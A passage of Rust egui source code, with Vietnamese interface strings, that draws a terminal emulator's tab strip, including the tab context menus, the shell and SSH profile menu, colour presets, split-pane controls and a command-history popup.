        let mut launch: Option<(&str, &str)> = None;
        let (mut ssh_open, mut ssh_edit) = (None::<(String, Vec<String>)>, None);
        let mut split: Option<Option<bool>> = None;
        let mut hist_act: Option<BlockAct> = None;
        // A rename that ended: (tab id, the text typed).
        let mut rename_done: Option<(u64, String)> = None;
        // A tab colour picked: (tab id, colour).
        let mut recolor: Option<(u64, Option<usize>)> = None;
        let mut snips_toggle = false;
        let mut prof_open = false;
        // "Open folder in Explorer" picked for a tab: its folder.
        let mut open_dir: Option<PathBuf> = None;
        // A popped-out tab's chip: bring its window up / put it back here (by window key).
        let (mut focus_pop, mut dock_pop) = (None::<u64>, None::<u64>);
        // Find / clear picked in the "more" menu of a narrow strip.
        let (mut more_find, mut more_clear) = (false, false);
        // Tab strip like the WebView app's: flat tabs, the active one in the terminal's colour.
        egui::Frame::new().fill(p.panel).inner_margin(egui::Margin { left: 8, right: 10, top: 6, bottom: STRIP_BOTTOM }).show(ui, |ui| {
            ui.set_width(ui.available_width());
            ui.spacing_mut().interact_size.y = 30.0;
            ui.horizontal(|ui| {
                ui.spacing_mut().item_spacing.x = 4.0;
                let strip_w = ui.available_width();
                // More tabs than fit even with cut titles: they scroll sideways (the wheel does it
                // too), so the new-tab buttons and the chips stay in view.
                let room = (strip_w - self.strip_right_w - 72.0).max(98.0);
                let act_id = self.tabs.get(self.active).map_or(0, |t| t.id);
                let seen = (act_id, self.active, room);
                let to_active = self.strip_seen != seen;
                self.strip_seen = seen;
                let mut tab_x: Vec<(f32, f32)> = Vec::with_capacity(n_tabs);
                // A tab being dragged: its index and the pointer.
                let mut drag: Option<(usize, f32)> = None;
                let (whole, outer_clip, line) = (ui.max_rect(), ui.clip_rect(), ui.painter().clone());
                ui.style_mut().always_scroll_the_only_direction = true;
                let area = egui::ScrollArea::horizontal().id_salt("term-tabs").max_width(room).scroll_source(egui::scroll_area::ScrollSource::MOUSE_WHEEL).scroll_bar_visibility(egui::scroll_area::ScrollBarVisibility::AlwaysHidden);
                let out = area.show(ui, |ui| ui.horizontal(|ui| {
                // Cut at the sides only: the active tab reaches down into the pane.
                ui.set_clip_rect(egui::Rect::from_x_y_ranges(ui.clip_rect().x_range(), outer_clip.y_range()));
                // Many tabs share the strip: titles are cut so the buttons at its right stay in view.
                // `room` has the new-tab buttons off already, tab_title_room takes them off itself.
                let title_max = tab_title_room(room + 72.0, n_tabs + self.popped.len());
                for (i, t) in self.tabs.iter().enumerate() {
                    let on = i == self.active;
                    let done = t.done.load(Ordering::SeqCst);
                    let agent = t.profile.id == "agent";
                    let (icon, tint) = match t.profile.id {
                        "agent" => (agent_icon(&t.profile.name), agent_rgb(&t.profile.name)),
                        "ssh" => ("remote", p.accent),
                        "cmd" => ("terminal", if on { colors().palette(p).fg2 } else { p.fg2 }),
                        "gitbash" => ("git", Color32::from_rgb(0xf0, 0x50, 0x33)),
                        "wsl" => ("linux", Color32::from_rgb(0xe9, 0x54, 0x20)),
                        _ => ("term", Color32::from_rgb(0x2f, 0x6f, 0xe4)),
                    };
                    let full = t.title();
                    let title: String = if full.chars().count() > 26 { full.chars().take(25).chain(['…']).collect() } else { full.clone() };
                    // Semibold (the active tab) is a little wider than the measure: a margin.
                    let title = crate::kit::elide(ui, &title, title_max - 4.0, 13.0);
                    let cut = title != full;
                    let font = if on { egui::FontId::new(13.0, crate::theme::semibold()) } else { egui::FontId::proportional(13.0) };
                    // The active tab is a piece of the terminal: its colors.
                    let tp = colors().palette(p);
                    let tcol = if on { if done { tp.fg3 } else { tp.fg } } else if done { p.fg3 } else { p.fg2 };
                    let galley = ui.painter().layout_no_wrap(title, font, tcol);
                    let renaming = self.rename.as_ref().is_some_and(|r| r.0 == t.id);
                    let w = if renaming { galley.size().x.max(150.0) + 62.0 } else { galley.size().x + 62.0 };
                    let (rect, _) = ui.allocate_exact_size(egui::vec2(w, 30.0), egui::Sense::hover());
                    // Known by its tab, not its place: a drag goes on after the tab has moved.
                    let b = ui.interact(rect, egui::Id::NULL.with(("term-tab-btn", t.id)), egui::Sense::click_and_drag());
                    let (h, _) = crate::kit::anim(ui, &b);
                    tab_x.push((rect.left(), rect.right()));
                    if b.drag_started_by(egui::PointerButton::Primary) {
                        self.active = i;
                    }
                    if b.dragged_by(egui::PointerButton::Primary) {
                        drag = b.interact_pointer_pos().map(|at| (i, at.x));
                        ui.ctx().set_cursor_icon(egui::CursorIcon::Grabbing);
                    }
                    if b.drag_stopped() {
                        self.want_focus = true;
                    }
                    if on && to_active {
                        b.scroll_to_me(None);
                    }
                    if on {
                        // Attached to the pane: the tab runs down through the strip's bottom margin
                        // and a little past it, where the pane (drawn next) covers its lower edge.
                        let alike = tp.dark == p.dark;
                        let bottom = rect.bottom() + STRIP_BOTTOM as f32;
                        if alike {
                            // Terminal and app look alike: a hairline under the strip, open under this tab.
                            line.hline(whole.left() - 8.0..=whole.right() + 10.0, bottom - 0.5, egui::Stroke::new(1.0, p.border));
                        }
                        let tab = egui::Rect::from_min_max(rect.min, egui::pos2(rect.right(), bottom + 2.0));
                        ui.painter().rect(tab, egui::CornerRadius { nw: 7, ne: 7, sw: 0, se: 0 }, tp.bg, egui::Stroke::new(1.0, if alike { p.border } else { tp.bg }), egui::StrokeKind::Inside);
                    } else if h > 0.0 {
                        ui.painter().rect_filled(rect, 7.0, p.bg3.gamma_multiply(h));
                    }
                    if let Some(c) = t.color.and_then(tab_rgb) {
                        // The tab's own colour: a bar along its top edge.
                        let bar = egui::Rect::from_min_max(rect.min + egui::vec2(6.0, 0.0), egui::pos2(rect.right() - 6.0, rect.top() + 3.0));
                        ui.painter().rect_filled(bar, egui::CornerRadius { nw: 2, ne: 2, sw: 0, se: 0 }, if on { c } else { c.gamma_multiply(0.75) });
                    }
                    let ic = egui::Rect::from_center_size(egui::pos2(rect.left() + 17.0, rect.center().y), egui::vec2(15.0, 15.0));
                    crate::icons::paint(ui, ic, icon, 15.0, if on || agent { tint } else { crate::kit::mix(p.fg3, tint, h) });
                    let (unseen, bell) = {
                        let g = t.parser.lock().unwrap();
                        (g.callbacks().unseen, g.callbacks().bell)
                    };
                    if done {
                        ui.painter().circle_filled(egui::pos2(ic.right(), ic.bottom()), 3.0, p.fg3);
                    } else if let (false, Some(ok)) = (on, unseen) {
                        let c = egui::pos2(ic.right(), ic.bottom());
                        ui.painter().circle_filled(c, 4.5, p.panel);
                        ui.painter().circle_filled(c, 3.2, if ok { OK_GREEN } else { FAIL_RED });
                    }
                    if let Some((_, text, focus)) = self.rename.as_mut().filter(|r| r.0 == t.id) {
                        // Renaming: a field where the title was. Enter or a click elsewhere keeps
                        // it, Esc gives up, an empty name goes back to the shell's title.
                        let er = egui::Rect::from_min_max(egui::pos2(rect.left() + 27.0, rect.top() + 4.0), egui::pos2(rect.right() - 28.0, rect.bottom() - 4.0));
                        let r = ui.put(er, egui::TextEdit::singleline(text).align(egui::Align2::LEFT_CENTER).font(egui::FontId::proportional(13.0)).margin(egui::vec2(4.0, 2.0)).desired_width(er.width()));
                        if std::mem::take(focus) {
                            r.request_focus();
                            if let Some(mut st) = egui::TextEdit::load_state(ui.ctx(), r.id) {
                                st.cursor.set_char_range(Some(egui::text::CCursorRange::two(egui::text::CCursor::new(0), egui::text::CCursor::new(text.chars().count()))));
                                st.store(ui.ctx(), r.id);
                            }
                        } else if r.lost_focus() || !r.has_focus() {
                            let esc = ui.input(|i| i.key_pressed(egui::Key::Escape));
                            rename_done = Some((t.id, if esc { t.name.clone().unwrap_or_default() } else { text.clone() }));
                        }
                    } else {
                        ui.painter().galley(egui::pos2(rect.left() + 31.0, rect.center().y - galley.size().y / 2.0), galley, tcol);
                    }
                    // Built only when the tooltip shows.
                    let ring = bell && !on;
                    let b = b.on_hover_ui(|ui| {
                        if cut {
                            ui.label(RichText::new(&full).family(crate::theme::semibold()).color(p.fg));
                        }
                        ui.label(format!("{} — {}", t.profile.name, t.shown_dir().display()));
                        if ring {
                            ui.label(RichText::new(crate::i18n::t("Có chuông báo (BEL) từ tab này")).size(11.5).color(crate::kit::warn_text(p)));
                        }
                        ui.label(RichText::new(crate::i18n::t("Nhấp đúp để đổi tên")).size(11.5).color(p.fg3));
                    });
                    if b.double_clicked() {
                        self.rename = Some((t.id, t.title(), true));
                    }
                    b.context_menu(|ui| {
                        if ui.button(crate::i18n::t("Đổi tên…")).clicked() {
                            self.rename = Some((t.id, t.title(), true));
                            ui.close();
                        }
                        if t.name.is_some() && ui.button(crate::i18n::t("Bỏ tên đặt")).clicked() {
                            rename_done = Some((t.id, String::new()));
                            ui.close();
                        }
                        ui.separator();
                        ui.label(RichText::new(crate::i18n::t("Màu tab")).size(11.5).color(p.fg3));
                        ui.horizontal(|ui| {
                            ui.spacing_mut().item_spacing.x = 4.0;
                            for (k, (name, _)) in TAB_COLORS.iter().enumerate() {
                                let c = tab_rgb(k).unwrap_or(p.accent);
                                let (r, resp) = ui.allocate_exact_size(egui::vec2(20.0, 20.0), egui::Sense::click());
                                let picked = t.color == Some(k);
                                ui.painter().circle_filled(r.center(), if resp.hovered() { 8.0 } else { 7.0 }, c);
                                if picked {
                                    ui.painter().circle_stroke(r.center(), 9.5, egui::Stroke::new(1.5, p.fg));
                                }
                                if resp.on_hover_text(crate::i18n::t(name)).on_hover_cursor(egui::CursorIcon::PointingHand).clicked() {
                                    recolor = Some((t.id, Some(k)));
                                    ui.close();
                                }
                            }
                        });
                        if t.color.is_some() && ui.button(crate::i18n::t("Bỏ màu tab")).clicked() {
                            recolor = Some((t.id, None));
                            ui.close();
                        }
                        ui.separator();
                        if ui.button(crate::i18n::t("Lưu output ra file…")).clicked() {
                            self.export = Some(t.id);
                            ui.close();
                        }
                        // The tab's folder (an SSH tab's is on the other host: none).
                        if t.profile.id != "ssh" {
                            if ui.button(crate::i18n::t("Sao chép đường dẫn thư mục")).clicked() {
                                ui.ctx().copy_text(t.shown_dir().to_string_lossy().into_owned());
                                crate::kit::toast(ui.ctx(), crate::kit::Kind::Ok, crate::i18n::t("Đã sao chép đường dẫn thư mục"));
                                ui.close();
                            }
                            if ui.button(crate::i18n::t("Mở thư mục trong Explorer")).clicked() {
                                open_dir = Some(t.shown_dir());
                                ui.close();
                            }
                        }
                        if ui.button(crate::i18n::t("Nhân bản tab")).clicked() {
                            dup = Some(i);
                            ui.close();
                        }
                        if ui.button(crate::i18n::t("Mở trong cửa sổ riêng")).clicked() {
                            self.pop_req = Some(t.id);
                            ui.close();
                        }
                        ui.separator();
                        if ui.add_enabled(i > 0, egui::Button::new(crate::i18n::t("Chuyển sang trái"))).clicked() {
                            moved = Some((i, -1));
                            ui.close();
                        }
                        if ui.add_enabled(i + 1 < n_tabs, egui::Button::new(crate::i18n::t("Chuyển sang phải"))).clicked() {
                            moved = Some((i, 1));
                            ui.close();
                        }
                        ui.separator();
                        if ui.button(crate::i18n::t("Đóng tab")).clicked() {
                            close = Some(vec![t.id]);
                            ui.close();
                        }
                        if ui.add_enabled(n_tabs > 1, egui::Button::new(crate::i18n::t("Đóng các tab khác"))).clicked() {
                            close = Some(all_ids.iter().copied().filter(|x| *x != t.id).collect());
                            ui.close();
                        }
                        if ui.add_enabled(i + 1 < n_tabs, egui::Button::new(crate::i18n::t("Đóng các tab bên phải"))).clicked() {
                            close = Some(all_ids[i + 1..].to_vec());
                            ui.close();
                        }
                        if ui.add_enabled(n_closed > 0, egui::Button::new(crate::i18n::t("Mở lại tab vừa đóng"))).clicked() {
                            reopen = true;
                            ui.close();
                        }
                    });
                    if b.clicked() {
                        self.active = i;
                        self.want_focus = true;
                    }
                    if b.middle_clicked() {
                        close = Some(vec![t.id]);
                    }
                    let xr = egui::Rect::from_center_size(egui::pos2(rect.right() - 15.0, rect.center().y), egui::vec2(18.0, 18.0));
                    let xb = ui.interact(xr, egui::Id::NULL.with(("term-close", t.id)), egui::Sense::click());
                    if xb.hovered() {
                        ui.painter().rect_filled(xr, 5.0, if on { tp.bg3 } else { crate::theme::bg4(p) });
                    }
                    if on || b.hovered() || xb.hovered() {
                        crate::icons::paint(ui, xr, "x", 12.0, match (on, xb.hovered()) {
                            (true, true) => tp.fg,
                            (true, false) => tp.fg2,
                            (false, true) => p.fg,
                            (false, false) => p.fg3,
                        });
                    } else if ring {
                        // A background tab rang the bell: a bell where the close button goes.
                        crate::icons::paint(ui, xr.shrink(2.0), "bell", 12.0, WARN_AMBER);
                    }
                    if xb.on_hover_text(crate::i18n::t("Đóng tab (Ctrl+Shift+W)")).clicked() {
                        close = Some(vec![t.id]);
                    }
                }
                // Tabs in their own windows: a chip each; a click brings that window up.
                for q in &self.popped {
                    let title = q.tab.title();
                    let title: String = if title.chars().count() > 20 { title.chars().take(19).chain(['…']).collect() } else { title };
                    let b = crate::kit::btn(ui, p, "external", &title).on_hover_text(crate::i18n::t("Đang mở trong cửa sổ riêng — bấm để chuyển tới"));
                    if b.clicked() {
                        focus_pop = Some(q.key);
                    }
                    b.context_menu(|ui| {
                        if ui.button(crate::i18n::t("Chuyển tới cửa sổ")).clicked() {
                            focus_pop = Some(q.key);
                            ui.close();
                        }
                        if ui.button(crate::i18n::t("Đưa về cửa sổ chính")).clicked() {
                            dock_pop = Some(q.key);
                            ui.close();
                        }
                    });
                }
                }));
                // Tabs hidden past an edge: the strip fades out there.
                let (view, off) = (out.inner_rect, out.state.clamped_offset().x);
                for (left, hidden) in [(true, off), (false, out.content_size.x - view.width() - off)] {
                    if hidden > 1.0 {
                        for k in 0..16 {
                            let x = if left { view.left() + k as f32 } else { view.right() - 1.0 - k as f32 };
                            line.vline(x + 0.5, view.y_range(), egui::Stroke::new(1.0, p.panel.gamma_multiply(1.0 - k as f32 / 16.0)));
                        }
                    }
                }
                if let Some(step) = drag.map(|(i, x)| (i, drag_step(&tab_x, i, x))).filter(|s| s.1 != 0) {
                    moved = Some(step);
                }
                ui.add_space(4.0);
                if crate::kit::icon_btn(ui, p, "plus", crate::i18n::t("Terminal mới (Ctrl+Shift+T)")).clicked() {
                    new = Some(self.default_profile.clone());
                }
                let more = crate::kit::icon_btn(ui, p, "chevron-down", crate::i18n::t("Chọn shell"));
                let list = self.profile_list();
                // Shells, SSH hosts and settings are a long list: it scrolls in a low window.
                let menu_h = (ui.ctx().content_rect().height() - 80.0).max(160.0);
                egui::Popup::menu(&more).show(|ui| egui::ScrollArea::vertical().max_height(menu_h).show(ui, |ui| {
                    ui.set_min_width(230.0);
                    for pr in &list {
                        let mark = if pr.key == self.default_profile { crate::i18n::t("  ✓ mặc định") } else { "" };
                        if ui.button(format!("{}{mark}", pr.name)).clicked() {
                            new = Some(pr.key.clone());
                            ui.close();
                        }
                    }
                    if ui.button(crate::i18n::t("Quản lý hồ sơ shell…")).clicked() {
                        prof_open = true;
                        ui.close();
                    }
                    ui.separator();
                    ui.label(RichText::new("SSH").size(11.5).color(p.fg3));
                    let hosts = ssh_cell().lock().unwrap().clone();
                    for (i, h) in hosts.iter().enumerate() {
                        // Edit and delete sit in the row: a right-click menu on a menu item never
                        // showed (egui keeps one popup open, so it closed the menu under it).
                        const ROW_W: f32 = 300.0;
                        ui.horizontal(|ui| {
                            ui.spacing_mut().item_spacing.x = 2.0;
                            let full = format!("{}  ·  {}", h.name, h.target);
                            let short = crate::kit::elide(ui, &full, ROW_W - 68.0, 13.0);
                            let b = ui.allocate_ui_with_layout(egui::vec2(ROW_W - 52.0, 26.0), egui::Layout::top_down_justified(egui::Align::Min), |ui| ui.button(&short)).inner;
                            let b = if short != full { b.on_hover_text(&full) } else { b };
                            if b.clicked() {
                                if ssh_target_problem(&h.target).is_some() {
                                    // A target saved before the check: fix it first, never run it.
                                    ssh_edit = Some((Some(i), h.clone()));
                                } else {
                                    ssh_open = Some((h.name.clone(), h.args()));
                                }
                                ui.close();
                            }
                            if crate::kit::icon_btn(ui, p, "edit", crate::i18n::t("Sửa")).clicked() {
                                ssh_edit = Some((Some(i), h.clone()));
                                ui.close();
                            }
                            if crate::kit::icon_btn(ui, p, "trash", crate::i18n::t("Xoá")).clicked() {
                                self.ssh_del_ask = Some(i);
                                ui.close();
                            }
                        });
                    }
                    for h in ssh_config_hosts() {
                        if ui.button(format!("{h}  ·  ~/.ssh/config")).clicked() {
                            ssh_open = Some((h.clone(), vec![h]));
                            ui.close();
                        }
                    }
                    if ui.button(crate::i18n::t("Thêm kết nối SSH…")).clicked() {
                        ssh_edit = Some((None, SshHost { port: 22, ..Default::default() }));
                        ui.close();
                    }
                    ui.separator();
                    ui.label(RichText::new(crate::i18n::t("Mặc định cho tab mới")).size(11.5).color(p.fg3));
                    for pr in &list {
                        if ui.radio(pr.key == self.default_profile, pr.name.as_str()).clicked() {
                            self.default_profile = pr.key.clone();
                            self.persist(Changed::Profile);
                        }
                    }
                    ui.separator();
                    let mut warn = self.paste_warn;
                    if ui.checkbox(&mut warn, crate::i18n::t("Hỏi trước khi dán nhiều dòng")).changed() {
                        self.paste_warn = warn;
                        self.persist(Changed::PasteWarn);
                    }
                    let mut cos = self.copy_on_select;
                    if ui.checkbox(&mut cos, crate::i18n::t("Tự sao chép khi bôi đen")).on_hover_text(crate::i18n::t("Thả chuột (hoặc nhấp đúp / nhấp ba lần) là văn bản đã chọn vào clipboard, không cần Ctrl+C")).changed() {
                        self.copy_on_select = cos;
                        self.persist(Changed::CopyOnSelect);
                    }
                    let mut coe = self.close_on_exit;
                    if ui.checkbox(&mut coe, crate::i18n::t("Tự đóng tab khi shell thoát")).on_hover_text(crate::i18n::t("Gõ exit hoặc Ctrl+D là tab đóng luôn. Shell thoát vì lỗi (mã khác 0) vẫn giữ tab để xem lại.")).changed() {
                        self.close_on_exit = coe;
                        self.persist(Changed::CloseOnExit);
                    }
                    let mut fl = self.flash;
                    if ui.checkbox(&mut fl, crate::i18n::t("Nháy thanh tác vụ khi lệnh dài chạy xong")).on_hover_text(crate::i18n::t("Lệnh chạy từ 10 giây trở lên, xong khi bạn đang ở ứng dụng khác")).changed() {
                        self.flash = fl;
                        self.persist(Changed::Flash);
                    }
                    if self.embedded.is_none() {
                        let mut on = self.restore;
                        if ui.checkbox(&mut on, crate::i18n::t("Mở lại các tab khi khởi động")).on_hover_text(crate::i18n::t("Shell, thư mục, tên và màu của từng tab (không gồm SSH và AI)")).changed() {
                            self.restore = on;
                            self.persist(Changed::Restore);
                            if on {
                                self.persist(Changed::Tabs);
                            }
                        }
                    }
                    ui.separator();
                    ui.label(RichText::new(crate::i18n::t("Số dòng cuộn lại (tab mới)")).size(11.5).color(p.fg3)).on_hover_text(crate::i18n::t("Các tab đang mở giữ số dòng cũ. Càng nhiều dòng càng tốn bộ nhớ."));
                    ui.horizontal(|ui| {
                        for n in SCROLLBACK_CHOICES {
                            if ui.selectable_label(self.scrollback == n, fmt_lines(n)).clicked() && self.scrollback != n {
                                self.scrollback = n;
                                self.persist(Changed::Scrollback);
                            }
                        }
                    });
                }));
                // Not room for every chip beside the tabs at their narrowest (a popped-out
                // Terminal, Code's panel in a narrow window): find, clear, snippets, split and the
                // keys fold into one "more" menu, so the chips never cover the tabs.
                let compact = !agents_fit(strip_w, n_tabs, self.popped.len(), FULL_CHIPS_W);
                ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                    if self.embedded.is_none() && !compact {
                        // Shown on hover; a click keeps it open.
                        let kb = chip_btn(ui, p, "keyboard", "").on_hover_ui(|ui| keys_ui(ui, p, key_records));
                        egui::Popup::menu(&kb).close_behavior(egui::PopupCloseBehavior::CloseOnClickOutside).show(|ui| keys_ui(ui, p, key_records));
                    }
                    let cb = chip_btn_on(ui, p, "palette", crate::i18n::t("Màu Terminal"), self.colors_open);
                    let mut picked: Option<Colors> = None;
                    if std::mem::take(&mut self.demo_colors) || cb.clicked() {
                        self.colors_open = !self.colors_open;
                    }
                    let mut open = self.colors_open;
                    let menu = egui::Popup::menu(&cb).open_bool(&mut open).close_behavior(egui::PopupCloseBehavior::IgnoreClicks).show(|ui| {
                        ui.set_width(236.0);
                        let cur = colors();
                        let h = |v: u32| Color32::from_rgb((v >> 16) as u8, (v >> 8) as u8, v as u8);
                        let row = |ui: &mut egui::Ui, id: &str, name: &str, bg: Color32, fg: Color32| {
                            let on = cur.preset == id;
                            let (r, resp) = ui.allocate_exact_size(egui::vec2(236.0, 30.0), egui::Sense::click());
                            if on {
                                ui.painter().rect_filled(r, 6.0, p.sel);
                            } else if resp.hovered() {
                                ui.painter().rect_filled(r, 6.0, p.bg3);
                            }
                            let sw = egui::Rect::from_min_size(egui::pos2(r.left() + 8.0, r.center().y - 9.0), egui::vec2(34.0, 18.0));
                            // A border that shows a dark swatch on a dark menu.
                            ui.painter().rect(sw, 4.0, bg, egui::Stroke::new(1.0, crate::kit::mix(p.border, p.fg, 0.35)), egui::StrokeKind::Inside);
                            ui.painter().text(sw.center(), egui::Align2::CENTER_CENTER, ">_", egui::FontId::monospace(10.5), fg);
                            // The selected row: the fill marks it, the text stays readable on it.
                            let font = if on { egui::FontId::new(13.0, crate::theme::semibold()) } else { egui::FontId::proportional(13.0) };
                            ui.painter().text(egui::pos2(sw.right() + 10.0, r.center().y), egui::Align2::LEFT_CENTER, name, font, p.fg);
                            resp.on_hover_cursor(egui::CursorIcon::PointingHand).clicked()
                        };
                        for (id, name, bg, fg) in COLOR_PRESETS {
                            if row(ui, id, crate::i18n::t(name), h(*bg), h(*fg)) {
                                picked = Some(Colors { preset: id.to_string(), ..cur.clone() });
                            }
                        }
                        if row(ui, "app", crate::i18n::t("Theo giao diện ứng dụng"), term_bg(p), p.fg) {
                            picked = Some(Colors { preset: "app".into(), ..cur.clone() });
                        }
                        let custom = Color32::from_rgb(cur.bg[0], cur.bg[1], cur.bg[2]);
                        if row(ui, "custom", crate::i18n::t("Tự chọn màu"), custom, Color32::from_rgb(cur.fg[0], cur.fg[1], cur.fg[2])) {
                            // Start the custom colors from what is on screen now.
                            let (b, f) = cur.pair(p);
                            picked = Some(Colors { preset: "custom".into(), bg: [b.r(), b.g(), b.b()], fg: [f.r(), f.g(), f.b()] });
                        }
                        if cur.preset == "custom" {
                            ui.separator();
                            let mut c = cur.clone();
                            ui.horizontal(|ui| {
                                ui.add_space(8.0);
                                ui.color_edit_button_srgb(&mut c.bg);
                                ui.label(crate::i18n::t("Nền"));
                                ui.add_space(12.0);
                                ui.color_edit_button_srgb(&mut c.fg);
                                ui.label(crate::i18n::t("Chữ"));
                            });
                            if c != cur {
                                picked = Some(c);
                            }
                        }
                    });
                    if let Some(menu) = menu {
                        // Closed by Esc or a press outside it, unless that press is in a color
                        // picker (the one popup egui tracks while this menu is open).
                        let picker = egui::Popup::is_any_open(ui.ctx());
                        let (esc, out) = ui.input(|i| (i.key_pressed(egui::Key::Escape), i.pointer.any_pressed() && i.pointer.interact_pos().is_some_and(|at| !menu.response.rect.contains(at) && !cb.rect.contains(at))));
                        if !picker && (esc || out) {
                            open = false;
                        }
                    }
                    self.colors_open = open;
                    if let Some(c) = picked {
                        *colors_cell().lock().unwrap() = c;
                        self.colors_dirty = true;
                    }
                    // Dragging in a picker changes the color every frame: one write when it ends.
                    if self.colors_dirty && !ui.input(|i| i.pointer.any_down()) {
                        self.colors_dirty = false;
                        self.persist(Changed::Colors);
                    }
                    if compact && !self.tabs.is_empty() {
                        let mb = chip_btn(ui, p, "more", crate::i18n::t("Thao tác khác"));
                        egui::Popup::menu(&mb).show(|ui| {
                            ui.set_min_width(230.0);
                            let item = |ui: &mut egui::Ui, text: &str, keys: &str| ui.add(egui::Button::new(text).shortcut_text(keys).min_size(egui::vec2(0.0, 24.0))).clicked();
                            if item(ui, crate::i18n::t("Tìm trong output"), "Ctrl+Shift+F") {
                                more_find = true;
                                ui.close();
                            }
                            if item(ui, crate::i18n::t("Xoá màn hình"), "") {
                                more_clear = true;
                                ui.close();
                            }
                            if item(ui, crate::i18n::t("Đoạn lệnh đã lưu…"), if self.embedded.is_none() { "Ctrl+Shift+P" } else { "" }) {
                                snips_toggle = true;
                                ui.close();
                            }
                            ui.separator();
                            if item(ui, crate::i18n::t("Chia dọc — cạnh nhau"), if self.embedded.is_none() { "Alt+Shift+D" } else { "" }) {
                                split = Some(Some(true));
                                ui.close();
                            }
                            if item(ui, crate::i18n::t("Chia ngang — trên dưới"), "") {
                                split = Some(Some(false));
                                ui.close();
                            }
                            if self.split.is_some() {
                                if item(ui, crate::i18n::t("Bỏ chia"), "") {
                                    split = Some(None);
                                    ui.close();
                                }
                                let mut on = self.broadcast;
                                if ui.checkbox(&mut on, crate::i18n::t("Gửi phím tới cả hai khung")).changed() {
                                    self.broadcast = on;
                                    self.want_focus = true;
                                    ui.close();
                                }
                            }
                            if self.embedded.is_none() {
                                ui.separator();
                                ui.menu_button(crate::i18n::t("Phím tắt"), |ui| keys_ui(ui, p, key_records));
                            }
                        });
                    }
                    if !compact && !self.tabs.is_empty() {
                        let sb = chip_btn(ui, p, "split", crate::i18n::t("Chia màn hình (Alt+Shift+D)"));
                        egui::Popup::menu(&sb).show(|ui| {
                            if ui.button(crate::i18n::t("Chia dọc — cạnh nhau")).clicked() {
                                split = Some(Some(true));
                                ui.close();
                            }
                            if ui.button(crate::i18n::t("Chia ngang — trên dưới")).clicked() {
                                split = Some(Some(false));
                                ui.close();
                            }
                            if self.split.is_some() && ui.button(crate::i18n::t("Bỏ chia")).clicked() {
                                split = Some(None);
                                ui.close();
                            }
                            if self.split.is_some() {
                                ui.separator();
                                let mut on = self.broadcast;
                                if ui.checkbox(&mut on, crate::i18n::t("Gửi phím tới cả hai khung")).on_hover_text(crate::i18n::t("Mọi phím gõ trong khung này cũng được gửi sang khung kia. Cẩn thận: lệnh sẽ chạy ở cả hai shell.")).changed() {
                                    self.broadcast = on;
                                    self.want_focus = true;
                                    ui.close();
                                }
                            }
                        });
                    }
                    if !compact {
                        let sn = chip_btn_on(ui, p, "snippet", "", self.snips.is_some());
                        let tip = if self.embedded.is_none() { crate::i18n::t("Đoạn lệnh đã lưu (Ctrl+Shift+P) — dán vào dấu nhắc, không tự chạy") } else { crate::i18n::t("Đoạn lệnh đã lưu — dán vào dấu nhắc, không tự chạy") };
                        if sn.on_hover_text(tip).clicked() {
                            snips_toggle = true;
                        }
                    }
                    if let Some(t) = self.tabs.get_mut(self.active) {
                        if !compact && chip_btn(ui, p, "trash", crate::i18n::t("Xoá màn hình và lịch sử cuộn")).clicked() {
                            clear_tab(&ui.ctx().clone(), t);
                            self.want_focus = true;
                        }
                        if !compact && chip_btn(ui, p, "search", crate::i18n::t("Tìm trong output (Ctrl+Shift+F)")).clicked() {
                            self.find.get_or_insert_with(Find::default).focus = true;
                        }
                        // Commands run in this tab (shell integration), newest first.
                        let blocks: Vec<(usize, Block)> = t.parser.lock().unwrap().callbacks().blocks.iter().enumerate().filter(|(_, b)| b.start.is_some()).map(|(i, b)| (i, b.clone())).collect();
                        let hb = chip_btn(ui, p, "history", crate::i18n::t("Lệnh đã chạy (Ctrl+Shift+↑ / ↓ để nhảy giữa các lệnh)"));
                        egui::Popup::menu(&hb).show(|ui| {
                            ui.set_width(dialog_width(460.0, ui.ctx().content_rect().width()));
                            if blocks.is_empty() {
                                ui.label(RichText::new(crate::i18n::t("Chưa có lệnh nào. PowerShell và Command Prompt tự đánh dấu từng lệnh.")).color(p.fg3));
                            }
                            egui::ScrollArea::vertical().max_height(420.0).show(ui, |ui| {
                                for (i, b) in blocks.iter().rev().take(60) {
                                    let i = *i;
                                    ui.horizontal(|ui| {
                                        let (r, _) = ui.allocate_exact_size(egui::vec2(10.0, 18.0), egui::Sense::hover());
                                        ui.painter().circle_filled(r.center(), 4.0, block_color(b, p));
                                        // The buttons and the time first (from the right), the command cut
                                        // to what they leave: a long one never pushes them out.
                                        ui.with_layout(egui::Layout::right_to_left(egui::Align::Center), |ui| {
                                            ui.spacing_mut().item_spacing.x = 4.0;
                                            if b.end.is_some() {
                                                if crate::kit::icon_btn(ui, p, "refresh", crate::i18n::t("Chạy lại")).clicked() {
                                                    hist_act = Some(BlockAct::Rerun(b.cmd.clone(), b.trusted));
                                                    ui.close();
                                                }
                                            } else {
                                                // Keeps the column of the buttons beside it.
                                                ui.allocate_exact_size(egui::vec2(24.0, 24.0), egui::Sense::hover());
                                            }
                                            if crate::kit::icon_btn(ui, p, "copy", crate::i18n::t("Sao chép output")).clicked() {
                                                hist_act = Some(BlockAct::CopyOut(i));
                                                ui.close();
                                            }
                                            if ui.add_enabled(!b.cmd.trim().is_empty(), |ui: &mut egui::Ui| crate::kit::icon_btn(ui, p, "save", crate::i18n::t("Lưu thành đoạn lệnh…"))).clicked() {
                                                hist_act = Some(BlockAct::Save(b.cmd.clone()));
                                                ui.close();
                                            }
                                            let info = match (b.took, b.exit) {
                                                (Some(d), Some(c)) if c != 0 => crate::i18n::tf(format!("mã {c} · {}", fmt_took(d))),
                                                (Some(d), _) => fmt_took(d),
                                                (None, _) => crate::i18n::t("đang chạy").to_string(),
                                            };
                                            ui.label(RichText::new(info).size(11.5).color(p.fg2));
                                            ui.add_space(6.0);
                                            ui.with_layout(egui::Layout::left_to_right(egui::Align::Center), |ui| {
                                                let mono = egui::FontId::monospace(12.5);
                                                let one = b.cmd.replace(['\r', '\n'], " ");
                                                let cmd = crate::kit::elide_with(&one, ui.available_width() - 8.0, |x| ui.fonts_mut(|g| g.layout_no_wrap(x.to_string(), mono.clone(), p.fg).size().x));
                                                let go = ui.add(egui::Button::new(RichText::new(&cmd).font(mono.clone()).color(p.fg)).frame(false));
                                                let tip = crate::i18n::t("Cuộn tới lệnh này");
                                                let go = if cmd != one { go.on_hover_text(format!("{}\n{tip}", b.cmd)) } else { go.on_hover_text(tip) };
                                                if go.clicked() {
                                                    hist_act = Some(BlockAct::Show(i));
                                                    ui.close();
                                                }
                                            });
                                        });
                                    });
